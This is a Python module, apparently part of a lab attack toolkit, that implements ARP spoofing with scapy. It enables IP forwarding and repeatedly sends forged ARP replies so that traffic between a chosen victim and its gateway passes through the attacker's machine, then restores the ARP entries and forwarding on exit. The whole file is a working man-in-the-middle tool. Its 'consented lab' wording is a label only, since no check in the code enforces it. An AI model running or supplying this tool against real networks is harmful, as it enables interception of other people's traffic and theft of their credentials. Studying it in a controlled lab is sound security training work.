"""ARP poisoning with forwarding for an explicitly selected, consented lab pair."""
from __future__ import annotations

import argparse
import platform
import signal
import subprocess
import time
from dataclasses import asdict, dataclass
from datetime import datetime, timezone

from scapy.all import ARP, Ether, get_if_hwaddr, sendp, srp  # type: ignore

from attack.paths import STATE_PATH, ensure_log_dir
from attack.state import write_json


def utc_now() -> str:
    return datetime.now(timezone.utc).isoformat()


def resolve_mac(ip: str, interface: str, timeout: float = 2.0) -> str:
    request = Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=ip)
    answered, _ = srp(request, iface=interface, timeout=timeout, retry=1, verbose=False)
    if not answered:
        raise RuntimeError(f"No ARP reply from {ip} on {interface}. Check the approved lab connection.")
    return answered[0][1].hwsrc.lower()


def forwarding_path() -> str:
    return "/proc/sys/net/ipv4/ip_forward" if platform.system() == "Linux" else "net.inet.ip.forwarding"


def set_ip_forwarding(enabled: bool) -> str | None:
    """Enable/restore host IPv4 forwarding and return the previous setting when readable."""
    if platform.system() == "Linux":
        path = "/proc/sys/net/ipv4/ip_forward"
        try:
            with open(path, encoding="utf-8") as handle:
                previous = handle.read().strip()
            with open(path, "w", encoding="utf-8") as handle:
                handle.write("1" if enabled else "0")
            return previous
        except OSError as error:
            raise RuntimeError("Unable to change Linux IP forwarding; run as root.") from error
    command = ["sysctl", "-n", "net.inet.ip.forwarding"]
    previous = subprocess.check_output(command, text=True).strip()
    subprocess.run(["sysctl", "-w", f"net.inet.ip.forwarding={1 if enabled else 0}"], check=True)
    return previous


@dataclass
class ArpSpoofer:
    interface: str
    victim_ip: str
    gateway_ip: str
    interval: float = 2.0
    victim_mac: str = ""
    gateway_mac: str = ""
    attacker_mac: str = ""
    original_forwarding: str | None = None
    running: bool = False
    manage_forwarding: bool = True

    def start(self) -> None:
        ensure_log_dir()
        # The dashboard supplies the MAC it just observed during its consented
        # discovery scan. Reusing it avoids a second ARP probe failing when a
        # phone briefly powers down its Wi-Fi radio after the scan.
        if not self.victim_mac:
            self.victim_mac = resolve_mac(self.victim_ip, self.interface)
        if not self.gateway_mac:
            self.gateway_mac = resolve_mac(self.gateway_ip, self.interface)
        self.attacker_mac = get_if_hwaddr(self.interface).lower()
        if self.manage_forwarding:
            self.original_forwarding = set_ip_forwarding(True)
        self.running = True
        self._write_state("running")
        print(f"[spoofer] victim {self.victim_ip} ({self.victim_mac}); gateway {self.gateway_ip} ({self.gateway_mac})")
        forwarding_message = "managed by dashboard" if not self.manage_forwarding else "enabled"
        print(f"[spoofer] IP forwarding {forwarding_message}; poisoning only the selected lab pair.")

    def poison_once(self) -> None:
        # Victim believes the gateway IP belongs to the attacker's MAC.
        sendp(Ether(dst=self.victim_mac, src=self.attacker_mac) /
              ARP(op=2, pdst=self.victim_ip, hwdst=self.victim_mac,
                  psrc=self.gateway_ip, hwsrc=self.attacker_mac), iface=self.interface, verbose=False)
        # Gateway believes the victim IP belongs to the attacker's MAC.
        sendp(Ether(dst=self.gateway_mac, src=self.attacker_mac) /
              ARP(op=2, pdst=self.gateway_ip, hwdst=self.gateway_mac,
                  psrc=self.victim_ip, hwsrc=self.attacker_mac), iface=self.interface, verbose=False)

    def restore(self) -> None:
        if not self.victim_mac or not self.gateway_mac:
            return
        print("[spoofer] Restoring ARP entries …")
        sendp(Ether(dst=self.victim_mac, src=self.gateway_mac) /
              ARP(op=2, pdst=self.victim_ip, hwdst=self.victim_mac,
                  psrc=self.gateway_ip, hwsrc=self.gateway_mac), count=4, iface=self.interface, verbose=False)
        sendp(Ether(dst=self.gateway_mac, src=self.victim_mac) /
              ARP(op=2, pdst=self.gateway_ip, hwdst=self.gateway_mac,
                  psrc=self.victim_ip, hwsrc=self.victim_mac), count=4, iface=self.interface, verbose=False)

    def stop(self) -> None:
        self.running = False
        self.restore()
        if self.manage_forwarding and self.original_forwarding is not None:
            set_ip_forwarding(self.original_forwarding == "1")
        self._write_state("stopped")
        print("[spoofer] Stopped and restored the previous forwarding setting.")

    def _write_state(self, status: str) -> None:
        write_json(STATE_PATH, {"status": status, "updated_at": utc_now(), "interface": self.interface,
                                "victim": {"ip": self.victim_ip, "mac": self.victim_mac},
                                "gateway": {"ip": self.gateway_ip, "mac": self.gateway_mac}})

    def run(self) -> None:
        self.start()
        try:
            while self.running:
                self.poison_once()
                time.sleep(self.interval)
        finally:
            self.stop()


def main() -> None:
    parser = argparse.ArgumentParser(description="Poison one explicit victim/gateway pair in the approved lab.")
    parser.add_argument("--interface", required=True)
    parser.add_argument("--victim", required=True)
    parser.add_argument("--gateway", required=True)
    parser.add_argument("--interval", type=float, default=2.0)
    parser.add_argument("--victim-mac", default="", help="MAC observed during the immediately preceding lab scan")
    arguments = parser.parse_args()
    spoofer = ArpSpoofer(arguments.interface, arguments.victim, arguments.gateway, arguments.interval,
                          victim_mac=arguments.victim_mac.lower())
    signal.signal(signal.SIGINT, lambda *_: setattr(spoofer, "running", False))
    signal.signal(signal.SIGTERM, lambda *_: setattr(spoofer, "running", False))
    spoofer.run()


if __name__ == "__main__":
    main()
